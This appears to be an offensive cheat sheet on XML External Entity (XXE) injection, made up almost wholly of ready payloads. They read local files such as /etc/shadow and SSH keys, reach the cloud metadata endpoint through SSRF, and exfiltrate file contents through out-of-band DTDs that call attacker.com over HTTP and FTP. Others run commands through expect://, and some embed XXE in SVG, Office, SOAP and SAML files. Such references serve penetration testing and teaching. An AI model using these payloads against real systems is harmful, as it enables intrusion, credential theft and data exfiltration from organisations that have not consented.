# XML External Entity (XXE) Injection

## Overview

XXE injection exploits XML parsers that process external entity references. When an application parses XML input with a weakly configured parser, an attacker can read local files, perform SSRF, or achieve remote code execution.

## Basic XXE - File Read

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<root>
  <data>&xxe;</data>
</root>
```

### Windows File Read

```xml
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///C:/Windows/System32/drivers/etc/hosts">
]>
<root>&xxe;</root>
```

### Interesting Files to Read

**Linux:**
```
file:///etc/passwd
file:///etc/shadow
file:///etc/hostname
file:///etc/hosts
file:///proc/self/environ
file:///proc/self/cmdline
file:///home/user/.ssh/id_rsa
file:///home/user/.bash_history
file:///var/log/apache2/access.log
file:///etc/nginx/nginx.conf
```

**Windows:**
```
file:///C:/Windows/win.ini
file:///C:/boot.ini
file:///C:/inetpub/wwwroot/web.config
```

## XXE to SSRF

```xml
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">
]>
<root>&xxe;</root>
```

```xml
<!-- Internal port scanning -->
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "http://127.0.0.1:8080/">
]>
<root>&xxe;</root>
```

## Blind XXE with Out-of-Band (OOB) Exfiltration

When entity content is not reflected in the response.

### Parameter Entity Approach

**Malicious DTD hosted on attacker server (`evil.dtd`):**
```xml
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://attacker.com/?data=%file;'>">
%eval;
%exfil;
```

**Payload sent to target:**
```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY % xxe SYSTEM "http://attacker.com/evil.dtd">
  %xxe;
]>
<root>test</root>
```

### FTP-Based Exfiltration

**Malicious DTD:**
```xml
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'ftp://attacker.com/%file;'>">
%eval;
%exfil;
```

Use `xxeserv` or a custom FTP server to receive multi-line file data.

## Error-Based XXE

Force an error message that includes the file content.

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY % file SYSTEM "file:///etc/passwd">
  <!ENTITY % eval "<!ENTITY &#x25; error SYSTEM 'file:///nonexistent/%file;'>">
  %eval;
  %error;
]>
<root>test</root>
```

The error message like "File not found: /nonexistent/root:x:0:0:..." leaks the content.

## Reading Files with Special Characters

### PHP Base64 Wrapper

```xml
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "php://filter/read=convert.base64-encode/resource=/etc/passwd">
]>
<root>&xxe;</root>
```

### CDATA Wrapping (for XML-breaking characters)

**Malicious DTD (`wrapper.dtd`):**
```xml
<!ENTITY % file SYSTEM "file:///etc/fstab">
<!ENTITY % start "<![CDATA[">
<!ENTITY % end "]]>">
<!ENTITY % eval "<!ENTITY &#x25; wrapped '%start;%file;%end;'>">
%eval;
```

**Payload:**
```xml
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY % dtd SYSTEM "http://attacker.com/wrapper.dtd">
  %dtd;
]>
<root>&wrapped;</root>
```

## XXE in Different Parsers

### Java (SAXParser, DocumentBuilder)

Java parsers are XXE-vulnerable by default.

```xml
<!-- Standard XXE works -->
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<root>&xxe;</root>

<!-- Java-specific: jar protocol for OOB -->
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "jar:http://attacker.com/evil.jar!/test.txt">
]>
```

### PHP (libxml2)

```xml
<!-- PHP stream wrappers -->
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=/etc/passwd">
]>

<!-- expect:// for RCE (if expect extension loaded) -->
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "expect://id">
]>
```

### Python (lxml, xml.etree)

```python
# lxml is vulnerable by default
# xml.etree.ElementTree is NOT vulnerable (no external entity support)
# defusedxml is the safe alternative
```

### .NET

```xml
<!-- .NET XmlDocument / XmlReader may be vulnerable depending on settings -->
<!-- .NET 4.5.2+ disables DTD processing by default -->
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///C:/Windows/win.ini">
]>
<root>&xxe;</root>
```

## XXE in Different Contexts

### SVG Upload

```xml
<?xml version="1.0" standalone="yes"?>
<!DOCTYPE svg [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<svg xmlns="http://www.w3.org/2000/svg" width="200" height="200">
  <text x="0" y="20">&xxe;</text>
</svg>
```

### XLSX / DOCX (Office Open XML)

Office documents are ZIP files containing XML. Modify `xl/sharedStrings.xml` or `[Content_Types].xml`:

```xml
<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<sst xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main">
  <si><t>&xxe;</t></si>
</sst>
```

### SOAP Request

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">
  <soap:Body>
    <getData>&xxe;</getData>
  </soap:Body>
</soap:Envelope>
```

### RSS / Atom Feed

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<rss version="2.0">
  <channel>
    <title>&xxe;</title>
    <item><title>Test</title></item>
  </channel>
</rss>
```

### SAML Response

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<samlp:Response xmlns:samlp="urn:oasis:names:tc:SAML:2.0:protocol">
  <saml:Issuer xmlns:saml="urn:oasis:names:tc:SAML:2.0:assertion">&xxe;</saml:Issuer>
</samlp:Response>
```

## XInclude Attacks

When you cannot control the entire XML document (e.g., your input is placed inside an existing XML structure):

```xml
<foo xmlns:xi="http://www.w3.org/2001/XInclude">
  <xi:include parse="text" href="file:///etc/passwd"/>
</foo>
```

## Detection Methodology

1. Identify XML input points (Content-Type: application/xml, text/xml, SOAP, file uploads)
2. Try changing Content-Type to `application/xml` or `text/xml` if JSON is used
3. Test basic entity declaration: `<!DOCTYPE foo [<!ENTITY xxe "test">]>` and use `&xxe;`
4. Attempt file read with `file:///etc/hostname`
5. If no reflection, try blind OOB with external DTD
6. Try error-based extraction
7. Test XInclude if you cannot inject a full DOCTYPE

## Content-Type Switching

Some APIs accept both JSON and XML. Try changing:

```
Content-Type: application/json
{"search": "term"}

# Switch to:
Content-Type: application/xml
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<search>&xxe;</search>
```

## Tools

- **XXEinjector**: Automated XXE exploitation with OOB
- **xxeserv**: FTP/HTTP server for OOB data exfiltration
- **Burp Suite**: Active scanner detects XXE
- **oxml_xxe**: Embed XXE payloads in DOCX/XLSX/PPTX
